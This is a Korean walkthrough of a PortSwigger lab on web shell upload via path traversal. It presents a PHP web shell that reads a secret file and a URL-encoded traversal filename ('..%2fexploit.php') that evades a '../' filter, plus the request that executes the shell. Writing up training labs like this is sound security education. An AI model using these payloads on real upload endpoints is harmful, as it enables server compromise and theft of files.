# 경로 순회를 이용한 웹 셸 업로드

- 원문: [Lab](https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-path-traversal)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

경로 순회로 웹 셸을 실행 가능한 위치에 업로드.

## 풀이

업로드 디렉터리에서는 PHP 실행이 막혀 있지만, 파일명에 트래버설을 넣어 실행되는 상위 디렉터리에 올린다.

1. 아바타로 이미지를 올리면 `GET /files/avatars/<img>`로 로드됨을 확인. 그 요청을 Repeater로.
2. 웹셸을 작성:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

3. 아바타로 업로드(PHP 허용). 하지만 `/files/avatars/exploit.php`는 실행 안 되고 평문 반환 → 그 디렉터리는 실행 비활성.
4. 업로드 요청의 `Content-Disposition` 파일명에 트래버설을 넣는다. `../`는 제거되므로 URL 인코딩:

```
Content-Disposition: form-data; name="avatar"; filename="..%2fexploit.php"
```

응답이 `avatars/../exploit.php`로 업로드됨(서버가 URL 디코딩).
5. `GET /files/avatars/..%2fexploit.php`로 상위 경로에서 실행된 secret을 읽어 제출.

## 포인트

- 파일명 트래버설(`..%2f`)로 실행 가능한 상위 디렉터리에 웹셸을 배치. 필터가 `../`만 제거하면 인코딩으로 우회.
